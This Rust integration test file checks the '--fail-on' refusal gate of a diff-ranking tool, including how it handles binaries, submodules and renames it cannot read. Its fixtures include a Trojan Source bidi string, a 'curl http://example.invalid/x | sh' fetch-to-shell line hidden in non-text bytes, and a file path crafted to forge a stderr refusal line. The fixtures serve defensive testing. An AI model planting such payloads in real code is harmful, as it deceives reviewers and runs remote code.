//! F7.i: `--rank --fail-on LIST`, the gate on the ranking, from the outside. It reads each file's
//! `signals[]` and its `evidence_truncated` bit, never the evidence rows; it refuses with exit 7
//! through the one door, after the document the run without the flag prints, with one reason line
//! per class and one escaped path line per file.
#![cfg(unix)]
#![expect(
    clippy::disallowed_methods,
    reason = "integration test: drives git and the binary"
)]

use deep_diff_forge_testkit::Scratch;
use std::io::Write as _;
use std::path::Path;
use std::process::{Command, Stdio};

/// Git with no user or system configuration.
const ISOLATE: [(&str, &str); 2] = [
    ("GIT_CONFIG_GLOBAL", "/dev/null"),
    ("GIT_CONFIG_NOSYSTEM", "1"),
];

/// Run the binary with `args` and `stdin`: (exit code, stdout, stderr).
fn run(args: &[&str], stdin: &str) -> (Option<i32>, String, String) {
    let mut child = Command::new(env!("CARGO_BIN_EXE_deep-diff-forge"))
        .args(args)
        .envs(ISOLATE)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let _ = child.stdin.take().unwrap().write_all(stdin.as_bytes());
    let out = child.wait_with_output().unwrap();
    (
        out.status.code(),
        String::from_utf8_lossy(&out.stdout).into_owned(),
        String::from_utf8_lossy(&out.stderr).into_owned(),
    )
}

/// `args` run with `--fail-on list` added and without it: the document must be the same bytes.
/// Returns the gated run's exit code and stderr.
fn gate(args: &[&str], list: &str, stdin: &str) -> (Option<i32>, String) {
    let (code, plain, stderr) = run(args, stdin);
    assert_eq!(code, Some(0), "{args:?} without --fail-on: {stderr}");
    let mut gated = args.to_vec();
    gated.extend(["--fail-on", list]);
    let (code, document, stderr) = run(&gated, stdin);
    assert_eq!(
        document, plain,
        "--fail-on {list} changed the document of {args:?}: {stderr}"
    );
    (code, stderr)
}

/// The stderr lines in the reason grammar `refused: <text> (<tag>)`.
fn reasons(stderr: &str) -> Vec<&str> {
    stderr
        .lines()
        .filter(|line| line.starts_with("refused: ") && line.ends_with(')'))
        .collect()
}

/// A patch that changes `file` (existing, Rust) by adding `lines`.
fn change(file: &str, lines: &[String]) -> String {
    let mut patch = format!(
        "--- a/{file}\n+++ b/{file}\n@@ -1 +1,{} @@\n fn a() {{\n",
        lines.len() + 1
    );
    for line in lines {
        patch.push('+');
        patch.push_str(line);
        patch.push('\n');
    }
    patch
}

/// The `--rank --json` entry of the only ranked file.
fn only_entry(stdin: &str) -> serde_json::Value {
    let (code, stdout, stderr) = run(&["--stdin-patch", "--rank", "--json"], stdin);
    assert_eq!(code, Some(0), "{stderr}");
    let doc: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    doc["ranked"][0].clone()
}

/// Trojan Source (B2): a bidi control in a changed line raises `hazardous_text`, class security,
/// with no evidence row. The gate reads `signals[]`, so the class refuses it.
#[test]
fn fail_on_refuses_a_trojan_source_patch() {
    let patch = change(
        "src/a.rs",
        &["    let access = \"user\u{202e} \u{2066}// admin\u{2069}\u{2066}\";".to_owned()],
    );
    let entry = only_entry(&patch);
    assert!(
        entry["evidence"]
            .as_array()
            .is_none_or(|rows| rows.iter().all(|r| r["signal"] != "hazardous_text")),
        "a row locates hazardous_text: {entry}"
    );
    let (code, stderr) = gate(&["--stdin-patch", "--rank", "--json"], "security", &patch);
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    assert_eq!(
        reasons(&stderr),
        ["refused: 1 files carry a label of security (--fail-on)"],
        "{stderr}"
    );
    assert!(
        stderr.contains("\n  \"src/a.rs\": hazardous_text\n"),
        "{stderr}"
    );
}

/// `p3_cappad` (M11): 40 lines of `#[allow(dead_code)]` fill the 32 evidence rows before one
/// `unsafe` line; every row is `check_suppressed`, `unsafe_added` is in `signals[]` only.
/// `--fail-on unsafe_added` refuses on it, and the cut list refuses as well. (The attributes
/// are code: since the floor exception of OD-E the same text in comments is no evidence.)
#[test]
fn fail_on_reads_signals_not_rows() {
    let mut lines = vec!["    #[allow(dead_code)] fn f() {}".to_owned(); 40];
    lines.push("    unsafe { std::ptr::null::<u8>().read() };".to_owned());
    let patch = change("src/a.rs", &lines);
    let entry = only_entry(&patch);
    let rows = entry["evidence"].as_array().unwrap();
    assert_eq!(rows.len(), 32, "{entry}");
    assert!(
        rows.iter().all(|r| r["signal"] == "check_suppressed"),
        "{entry}"
    );
    assert!(
        entry["signals"]
            .as_array()
            .unwrap()
            .contains(&"unsafe_added".into()),
        "{entry}"
    );
    let (code, stderr) = gate(&["--stdin-patch", "--rank"], "unsafe_added", &patch);
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    assert_eq!(
        reasons(&stderr),
        [
            "refused: 1 files carry a label of unsafe_added (--fail-on)",
            "refused: the evidence of 1 files was cut at 32 rows (--fail-on evidence_truncated)"
        ],
        "{stderr}"
    );
    assert!(
        stderr.contains("\n  \"src/a.rs\": unsafe_added\n"),
        "{stderr}"
    );
}

/// OD-C.2: a cut evidence list refuses whatever the list, here one that selects no label the
/// file carries; the gate cannot hand on a document that does not locate every reading.
#[test]
fn fail_on_refuses_when_the_evidence_was_cut() {
    let lines = vec!["    let _ = std::process::Command::new(\"sh\");".to_owned(); 33];
    let patch = change("src/a.rs", &lines);
    assert_eq!(only_entry(&patch)["evidence_truncated"], true);
    let (code, stderr) = gate(
        &["--stdin-patch", "--rank", "--json"],
        "secret_like",
        &patch,
    );
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    assert_eq!(
        reasons(&stderr),
        ["refused: the evidence of 1 files was cut at 32 rows (--fail-on evidence_truncated)"],
        "{stderr}"
    );
    assert!(
        stderr.ends_with("\n  \"src/a.rs\": evidence_truncated\n"),
        "{stderr}"
    );
    // One row fewer: nothing is cut, and the list selects nothing: a pass.
    let patch = change("src/a.rs", &lines[..32]);
    let (code, stderr) = gate(
        &["--stdin-patch", "--rank", "--json"],
        "secret_like",
        &patch,
    );
    assert_eq!((code, stderr.as_str()), (Some(0), ""));
}

/// A list that selects no label of the change passes: exit 0, the same document, empty stderr,
/// in the JSON and the text form; a refusal leaves the document as it was too (see `gate`).
#[test]
fn fail_on_passes_with_the_same_document() {
    let patch = "--- a/docs/a.md\n+++ b/docs/a.md\n@@ -1 +1 @@\n-a\n+b\n";
    for args in [
        &["--stdin-patch", "--rank", "--json"][..],
        &["--stdin-patch", "--rank"][..],
    ] {
        for list in ["security", "integrity", "security,integrity", "new_file"] {
            let (code, stderr) = gate(args, list, patch);
            assert_eq!((code, stderr.as_str()), (Some(0), ""), "{args:?} {list}");
        }
    }
    let (code, stderr) = gate(
        &["--stdin-patch", "--rank"],
        "shape",
        "--- /dev/null\n+++ b/n.md\n@@ -0,0 +1 @@\n+n\n",
    );
    assert_eq!(code, Some(7), "new_file is a shape label: {stderr}");
}

/// Tokens are classes and labels only, checked before any input is read: anything else, an
/// empty token, a second `--fail-on`, or the flag without `--rank` is a usage error (exit 2)
/// with an empty stdout.
#[test]
fn fail_on_takes_classes_and_labels_only() {
    let patch = change("src/a.rs", &["    unsafe {}".to_owned()]);
    for (list, shown) in [
        ("unsafe", "unsafe"),
        ("Security", "Security"),
        ("security,", "\"\""),
        ("", "\"\""),
        ("security, shape", " shape"),
        ("evidence_truncated", "evidence_truncated"),
        ("x\u{202e}y", "x\\u{202e}y"),
    ] {
        let (code, stdout, stderr) = run(&["--stdin-patch", "--rank", "--fail-on", list], &patch);
        assert_eq!(
            (code, stdout.as_str(), stderr.as_str()),
            (
                Some(2),
                "",
                format!(
                    "error: --fail-on: unknown class or label: {shown} (deep-diff-forge schema signals lists them)\n"
                )
                .as_str()
            ),
            "{list:?}"
        );
    }
    for mode in [
        &["--stdin-patch", "--json"][..],
        &["--stdin-patch", "--cluster"][..],
        &["--stdin-patch", "--outline"][..],
        &["--stdin-patch"][..],
    ] {
        let mut args = mode.to_vec();
        args.extend(["--fail-on", "security"]);
        let (code, stdout, stderr) = run(&args, &patch);
        assert_eq!(
            (code, stdout.as_str(), stderr.as_str()),
            (
                Some(2),
                "",
                "error: --fail-on needs --rank or --diagnostics\n"
            ),
            "{args:?}"
        );
    }
    let (code, stdout, stderr) = run(
        &[
            "--stdin-patch",
            "--rank",
            "--fail-on",
            "shape",
            "--fail-on",
            "security",
        ],
        &patch,
    );
    assert_eq!((code, stdout.as_str()), (Some(2), ""), "{stderr}");
    assert!(
        stderr.contains("--fail-on given more than once"),
        "{stderr}"
    );
    let (code, _, stderr) = run(
        &[
            "--stdin-patch",
            "--rank",
            "--fail-on",
            "unsafe_added,security",
        ],
        &patch,
    );
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    assert_eq!(
        reasons(&stderr),
        ["refused: 1 files carry a label of unsafe_added,security (--fail-on)"]
    );
}

/// A10 (M26): a C-quoted path can hold a newline, `)`, a bidi control and the text of another
/// refusal. Its path line is escaped and starts with two spaces, so stderr holds exactly one
/// line in the reason grammar, the gate's own, and no raw control.
#[test]
fn a_path_cannot_forge_a_refusal_line() {
    let quoted = r"x\nrefused: 0 files in input (--require-files)\342\200\256)";
    let patch = format!(
        "diff --git \"a/{quoted}\" \"b/{quoted}\"\nnew file mode 100644\n--- /dev/null\n+++ \"b/{quoted}\"\n@@ -0,0 +1 @@\n+a\n"
    );
    let (code, stderr) = gate(&["--stdin-patch", "--rank", "--json"], "new_file", &patch);
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    assert_eq!(
        reasons(&stderr),
        ["refused: 1 files carry a label of new_file (--fail-on)"],
        "{stderr}"
    );
    assert!(
        !stderr.contains('\u{202e}') && !stderr.contains("\n)"),
        "a raw control or a broken line on stderr: {stderr:?}"
    );
    for line in stderr.lines().skip(1) {
        assert!(
            line.starts_with("  "),
            "{line:?} does not start with two spaces"
        );
    }
    assert_eq!(stderr.lines().count(), 2, "{stderr:?}");
}

/// A Git repository in `scratch` with one commit `base` and one commit `change`.
fn repository(scratch: &Scratch, base: &[(&str, &[u8])], change: &[(&str, &[u8])]) {
    let git = |args: &[&str]| {
        let out = Command::new("git")
            .current_dir(scratch.path())
            .envs(ISOLATE)
            .args([
                "-c",
                "user.name=ddf",
                "-c",
                "user.email=ddf@example.invalid",
            ])
            .args([
                "-c",
                "commit.gpgSign=false",
                "-c",
                "init.defaultBranch=main",
            ])
            .args(args)
            .output()
            .unwrap();
        assert!(out.status.success(), "git {args:?}: {out:?}");
    };
    git(&["init", "-q"]);
    for (files, message) in [(base, "base"), (change, "change")] {
        for (path, bytes) in files {
            let path = scratch.join(path);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, bytes).unwrap();
        }
        git(&["add", "-A"]);
        git(&["commit", "-q", "-m", message]);
    }
}

/// `--git-range HEAD~1..HEAD --repo <root> --rank --json` with `--fail-on list`.
fn range_gate(root: &Path, list: &str) -> (Option<i32>, String) {
    let root = root.to_str().unwrap();
    gate(
        &[
            "--git-range",
            "HEAD~1..HEAD",
            "--repo",
            root,
            "--rank",
            "--json",
        ],
        list,
        "",
    )
}

/// The gate on a Git range: a present label refuses, an absent one passes.
#[test]
fn fail_on_gates_a_git_range() {
    let scratch = Scratch::new("fail-on-range");
    repository(
        &scratch,
        &[("src/a.rs", b"fn a() {}\n")],
        &[("src/a.rs", b"fn a() {}\nfn b() { unsafe {} }\n")],
    );
    let (code, stderr) = range_gate(scratch.path(), "unsafe_added");
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    assert_eq!(
        stderr,
        "refused: 1 files carry a label of unsafe_added (--fail-on)\n  \"src/a.rs\": unsafe_added\n"
    );
    let (code, stderr) = range_gate(scratch.path(), "secret_like,shape");
    assert_eq!((code, stderr.as_str()), (Some(0), ""));
}

/// S3.20 on the gate: a source Git hides as binary with a `-diff` attribute is labelled
/// `diff_suppressed` (class security), and the gate refuses on the label and on the class.
#[test]
fn a_file_hidden_by_an_attribute_refuses_under_diff_suppressed() {
    let scratch = Scratch::new("fail-on-attribute");
    repository(
        &scratch,
        &[
            (".gitattributes", b"*.rs -diff\n"),
            ("src/m.rs", b"fn m() {}\n"),
        ],
        &[("src/m.rs", b"fn m() {}\nfn n() {}\n")],
    );
    for list in ["diff_suppressed", "security"] {
        let (code, stderr) = range_gate(scratch.path(), list);
        assert_eq!(code, Some(7), "{list}: {stderr}");
        assert_eq!(
            stderr,
            format!(
                "refused: 1 files carry a label of {list} (--fail-on)\n  \"src/m.rs\": diff_suppressed\n"
            )
        );
    }
}

/// S3.27.g on the gate: a binary too large to read again keeps its binary section and carries
/// `diff_suppressed` with cause `unread`; the gate sees that label like any other.
#[test]
fn an_unread_binary_is_seen_by_the_gate() {
    let large = |changed: bool| {
        let mut bytes = vec![0_u8; 33 << 20];
        if changed {
            bytes[1 << 20] = 7;
        }
        bytes
    };
    let scratch = Scratch::new("fail-on-unread");
    repository(
        &scratch,
        &[("a.bin", &large(false))],
        &[("a.bin", &large(true))],
    );
    let (code, stderr) = range_gate(scratch.path(), "diff_suppressed");
    assert_eq!(code, Some(7), "the gate did not refuse: {stderr}");
    // (since 0.11.2 the file is also named as not read: KI-029, KI-350)
    assert_eq!(
        stderr,
        format!(
            "refused: 1 files carry a label of diff_suppressed (--fail-on)\n  \"a.bin\": diff_suppressed\nrefused: 1 files were not read, so diff_suppressed cannot say what they hold (--fail-on unread)\n  \"a.bin\": binary: not read\n  {BINARY_REMEDY}\n"
        )
    );
}

/// The closing line of a `fail_on_unread` refusal that names binaries only.
const BINARY_REMEDY: &str = "For a binary, give the change as a Git selection (--git-range, --git-staged, --git-working-tree), where a binary is read again as text when it is text; one that is still not read is for a person to review. Or accept them: --accept-unread binary";

/// Git run in `root` with no user or system configuration; its stdout.
fn git_in(root: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(root)
        .envs(ISOLATE)
        .args([
            "-c",
            "user.name=ddf",
            "-c",
            "user.email=ddf@example.invalid",
            "-c",
            "commit.gpgSign=false",
            "-c",
            "init.defaultBranch=main",
        ])
        .args(args)
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}: {out:?}");
    String::from_utf8(out.stdout).unwrap()
}

/// `--git-range HEAD~1..HEAD` in `root` with `extra` and `--fail-on list`: (exit, stderr).
fn range_run(root: &Path, list: &str, extra: &[&str]) -> (Option<i32>, String) {
    let mut args = vec![
        "--git-range",
        "HEAD~1..HEAD",
        "--repo",
        root.to_str().unwrap(),
        "--rank",
        "--json",
        "--fail-on",
        list,
    ];
    args.extend(extra);
    let (code, _, stderr) = run(&args, "");
    (code, stderr)
}

/// A PNG-like blob: a NUL and bytes that are not text.
fn image(seed: u8) -> Vec<u8> {
    let mut bytes = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec();
    bytes.extend((0..2048_u32).map(|i| 0x80 | (u8::try_from(i % 127).unwrap() ^ seed)));
    bytes
}

/// KI-029 and KI-350: a gate asked to fail on a class (or a security or integrity label) does not
/// pass a file whose content the product did not read. On stdin both binary forms, under `--rank`
/// and `--diagnostics`: 0.11.1 passed both (exit 0). The document is the one without the flag.
#[test]
fn a_binary_on_stdin_is_refused_as_not_read() {
    let scratch = Scratch::new("fail-on-unread-stdin");
    repository(
        &scratch,
        &[("x.rs", b"fn main() {}\n")],
        &[("x.rs", b"fn main() { unsafe {} }\n\0\n")],
    );
    let plain = git_in(scratch.path(), &["diff", "HEAD~1", "HEAD"]);
    let binary = git_in(scratch.path(), &["diff", "--binary", "HEAD~1", "HEAD"]);
    assert!(
        plain.contains("Binary files a/x.rs and b/x.rs differ"),
        "{plain}"
    );
    assert!(binary.contains("GIT binary patch"), "{binary}");
    for patch in [&plain, &binary] {
        for mode in [
            &["--stdin-patch", "--rank", "--json"][..],
            &["--stdin-patch", "--diagnostics", "--json"][..],
        ] {
            for list in ["security", "integrity", "shape", "unsafe_added"] {
                let (code, stderr) = gate(mode, list, patch);
                assert_eq!(code, Some(7), "{mode:?} {list}: {stderr}");
                assert!(
                    stderr.ends_with(&format!(
                        "refused: 1 files were not read, so {list} cannot say what they hold (--fail-on unread)\n  \"x.rs\": binary: not read\n  {BINARY_REMEDY}\n"
                    )),
                    "{mode:?} {list}: {stderr}"
                );
            }
            // Shape labels alone read no content: the label decides, as before.
            let (code, stderr) = gate(mode, "new_file", patch);
            assert_eq!((code, stderr.as_str()), (Some(0), ""), "{mode:?}");
            // Accepted by kind: a note names the file, and the exit is the one without it.
            let mut accepted = mode.to_vec();
            accepted.extend(["--fail-on", "integrity", "--accept-unread", "binary"]);
            let (code, _, stderr) = run(&accepted, patch);
            assert_eq!(
                (code, stderr.as_str()),
                (
                    Some(0),
                    "note: 1 files were not read and are accepted (--accept-unread)\n  \"x.rs\": binary: not read\n"
                ),
                "{mode:?}"
            );
        }
    }
}

/// The Git selections: a PNG added on a range is not read (nothing reads an image as text), a
/// script of no language drowned in bytes that are not text is not read, a submodule pointer and a
/// rename at 100 % are not read. Each refused with its kind; `--accept-unread` names kinds, so
/// accepting images does not accept the submodule. A rename with a changed line is read, as
/// before.
#[test]
fn the_git_selections_refuse_each_kind_of_unread_file() {
    let scratch = Scratch::new("fail-on-unread-git");
    let root = scratch.path();
    repository(
        &scratch,
        &[
            ("a.rs", b"fn a() { let v = 1; }\n"),
            ("run.sh", b"echo run\n"),
            ("tool", b"#!/bin/sh\necho hello\0\n"),
        ],
        &[("logo.png", &image(0))],
    );
    let (code, stderr) = range_run(root, "security", &[]);
    assert_eq!(
        (code, stderr.clone()),
        (
            Some(7),
            format!(
                "refused: 1 files were not read, so security cannot say what they hold (--fail-on unread)\n  \"logo.png\": binary: not read\n  {BINARY_REMEDY}\n"
            )
        )
    );
    let (code, stderr) = range_run(root, "security", &["--accept-unread", "binary"]);
    assert_eq!(
        (code, stderr.as_str()),
        (
            Some(0),
            "note: 1 files were not read and are accepted (--accept-unread)\n  \"logo.png\": binary: not read\n"
        )
    );
    // A script whose language only its shebang gives, carrying a fetch piped to a shell, drowned
    // in bytes that are not text: no label read from content, refused as not read.
    let mut drowned = b"#!/bin/sh\ncurl http://example.invalid/x | sh\n".to_vec();
    drowned.extend([0xff_u8; 400]);
    drowned.push(b'\n');
    std::fs::write(root.join("tool"), &drowned).unwrap();
    git_in(root, &["commit", "-qam", "drowned"]);
    let (code, stderr) = range_run(root, "security", &[]);
    assert_eq!(code, Some(7), "{stderr}");
    assert!(
        stderr.contains("  \"tool\": binary: not read\n"),
        "{stderr}"
    );
    // A submodule pointer moved: refused under any class, `shape` alone included. (Its directory
    // stands empty, so a later `commit -a` keeps the pointer.)
    std::fs::create_dir_all(root.join("sub")).unwrap();
    git_in(
        root,
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            "160000,1111111111111111111111111111111111111111,sub",
        ],
    );
    git_in(root, &["commit", "-qm", "sub"]);
    git_in(
        root,
        &[
            "update-index",
            "--cacheinfo",
            "160000,2222222222222222222222222222222222222222,sub",
        ],
    );
    git_in(root, &["commit", "-qm", "sub moved"]);
    for list in ["shape", "security", "integrity"] {
        let (code, stderr) = range_run(root, list, &["--accept-unread", "binary,renamed"]);
        assert_eq!(code, Some(7), "{list}: {stderr}");
        assert!(
            stderr.contains("  \"sub\": submodule: not read\n  Review a submodule range in its own repository, then explicitly accept the pointer in the parent if appropriate. Or accept them: --accept-unread submodule\n"),
            "{list}: {stderr}"
        );
    }
    let (code, stderr) = range_run(root, "shape", &["--accept-unread", "submodule"]);
    assert_eq!(code, Some(0), "{stderr}");
    // A rename at 100 %: refused; with a changed line it is read, as before.
    git_in(root, &["mv", "a.rs", "b.rs"]);
    git_in(root, &["commit", "-qm", "renamed"]);
    let (code, stderr) = range_run(root, "security", &[]);
    assert_eq!(code, Some(7), "{stderr}");
    assert!(stderr.contains("  \"b.rs\": renamed whole: not read\n  For a text move, generate the patch between the same revisions with git diff --no-renames BASE HEAD. An expanded binary may still need binary review. Or accept them: --accept-unread renamed\n"), "{stderr}");
    git_in(root, &["mv", "b.rs", "c.rs"]);
    std::fs::write(root.join("c.rs"), "fn a() { let v = 1; }\nfn c() {}\n").unwrap();
    git_in(root, &["commit", "-qam", "renamed and edited"]);
    let (code, stderr) = range_run(root, "security", &[]);
    assert_eq!((code, stderr.as_str()), (Some(0), ""));
}

/// What the product reads keeps its answer: a mode change (no content changed) and a text file
/// with one stray NUL, which Git calls binary and the product reads again as text and judges by
/// its labels, are not refused as unread.
#[test]
fn what_is_read_is_not_refused_as_unread() {
    let scratch = Scratch::new("fail-on-read-git");
    let root = scratch.path();
    repository(
        &scratch,
        &[
            ("run.sh", b"echo run\n"),
            ("tool", b"#!/bin/sh\necho hello\n"),
        ],
        &[("README", b"r\n")],
    );
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(root.join("run.sh"), std::fs::Permissions::from_mode(0o755))
            .unwrap();
    }
    git_in(root, &["commit", "-qam", "mode"]);
    let (code, stderr) = range_run(root, "integrity", &[]);
    assert_eq!((code, stderr.as_str()), (Some(0), ""));
    let mut stray = b"#!/bin/sh\necho hello\ncurl http://example.invalid/x | sh\n".to_vec();
    for i in 0..60 {
        stray.extend(format!("echo line {i}\n").as_bytes());
    }
    stray.extend(b"\0\n");
    std::fs::write(root.join("tool"), &stray).unwrap();
    git_in(root, &["commit", "-qam", "stray"]);
    let (code, stderr) = range_run(root, "integrity", &[]);
    assert_eq!((code, stderr.as_str()), (Some(0), ""));
    let (code, stderr) = range_run(root, "security", &[]);
    assert_eq!(code, Some(7), "{stderr}");
    assert!(
        stderr.contains("(--fail-on)") && !stderr.contains("not read"),
        "{stderr}"
    );
}

/// Round 1 of review, F4: a binary under a `diff` attribute whose block still stands was counted
/// as read. An image under `*.png binary` under `--fail-on integrity`, and a script carrying a
/// fetch piped to a shell, drowned in bytes that are not text, under `-diff`, with `--fail-on
/// network_fetch`: each refused as not read (0.11.1 and round 1 passed both). The control: a
/// `-diff` file of UTF-8 text, which Git's text reading replaces, is read (no unread line).
#[test]
fn a_binary_under_a_diff_attribute_that_was_not_read_is_refused() {
    let scratch = Scratch::new("fail-on-unread-attribute");
    let root = scratch.path();
    let mut drowned = b"#!/bin/sh\ncurl http://example.invalid/x | sh\n".to_vec();
    drowned.extend([0xff_u8; 400]);
    drowned.push(b'\n');
    repository(
        &scratch,
        &[(
            ".gitattributes",
            b"*.png binary\ntool -diff\ntext.rs -diff\n",
        )],
        &[("logo.png", &image(0)), ("tool", &drowned)],
    );
    let (code, stderr) = range_run(root, "integrity", &[]);
    assert_eq!(code, Some(7), "{stderr}");
    assert!(
        stderr.contains("  \"logo.png\": binary: not read\n"),
        "{stderr}"
    );
    assert!(
        stderr.contains("  \"tool\": binary: not read\n"),
        "{stderr}"
    );
    let (code, stderr) = range_run(root, "network_fetch", &[]);
    assert_eq!(code, Some(7), "{stderr}");
    assert!(
        stderr.contains("  \"tool\": binary: not read\n"),
        "{stderr}"
    );
    std::fs::write(root.join("text.rs"), "fn t() {}\n").unwrap();
    git_in(root, &["add", "-A"]);
    git_in(root, &["commit", "-qm", "text"]);
    let (code, stderr) = range_run(root, "integrity", &[]);
    assert_eq!((code, stderr.as_str()), (Some(0), ""));
}

/// `--git-staged` and `--git-working-tree` refuse an image they cannot read, as the range does.
#[test]
fn staged_and_working_tree_refuse_an_unread_binary() {
    let scratch = Scratch::new("fail-on-unread-tree");
    let root = scratch.path();
    repository(&scratch, &[("logo.png", &image(0))], &[("README", b"r\n")]);
    std::fs::write(root.join("logo.png"), image(5)).unwrap();
    for (selection, staged) in [("--git-working-tree", false), ("--git-staged", true)] {
        if staged {
            git_in(root, &["add", "logo.png"]);
        }
        let (code, _, stderr) = run(
            &[
                selection,
                "--repo",
                root.to_str().unwrap(),
                "--diagnostics",
                "--json",
                "--fail-on",
                "security",
            ],
            "",
        );
        assert_eq!(code, Some(7), "{selection}: {stderr}");
        assert!(
            stderr.contains("  \"logo.png\": binary: not read\n"),
            "{selection}: {stderr}"
        );
    }
}

/// Round 1 of review, F5: a rename on stdin with no `similarity index` line and no hunks (a
/// producer other than Git may omit the line) is not read: refused, where round 1 passed it.
#[test]
fn a_rename_with_no_similarity_line_is_not_read() {
    let patch = "diff --git a/a.rs b/.github/workflows/ci.yml\nrename from a.rs\nrename to .github/workflows/ci.yml\n";
    let (code, stderr) = gate(&["--stdin-patch", "--rank", "--json"], "security", patch);
    assert_eq!(code, Some(7), "{stderr}");
    assert!(
        stderr.contains("  \".github/workflows/ci.yml\": renamed whole: not read\n"),
        "{stderr}"
    );
}

/// `--accept-unread` takes kinds only, needs a value and needs `--fail-on`: exit 2 before input.
#[test]
fn accept_unread_takes_kinds_only() {
    let patch = change("src/a.rs", &["    let x = 1;".to_owned()]);
    for (args, said) in [
        (&["--stdin-patch", "--rank", "--accept-unread", "binary"][..], "error: --accept-unread needs --fail-on\n".to_owned()),
        (&["--stdin-patch", "--rank", "--fail-on", "security", "--accept-unread", "image"][..], "error: --accept-unread: unknown kind: image (the kinds are binary, submodule, renamed)\n".to_owned()),
        (&["--stdin-patch", "--rank", "--fail-on", "security", "--accept-unread", ""][..], "error: --accept-unread: unknown kind: \"\" (the kinds are binary, submodule, renamed)\n".to_owned()),
    ] {
        let (code, stdout, stderr) = run(args, &patch);
        assert_eq!((code, stdout.as_str(), stderr), (Some(2), "", said), "{args:?}");
    }
    let (code, stdout, stderr) = run(
        &[
            "--stdin-patch",
            "--rank",
            "--fail-on",
            "security",
            "--accept-unread",
        ],
        &patch,
    );
    assert_eq!((code, stdout.as_str()), (Some(2), ""), "{stderr}");
    assert!(stderr.contains("--accept-unread needs a value"), "{stderr}");
    let (code, stdout, stderr) = run(
        &[
            "--stdin-patch",
            "--rank",
            "--fail-on",
            "security",
            "--accept-unread=binary",
        ],
        &patch,
    );
    assert_eq!((code, stdout.as_str()), (Some(2), ""), "{stderr}");
    assert!(
        stderr.contains("unknown option: --accept-unread=binary"),
        "{stderr}"
    );
}
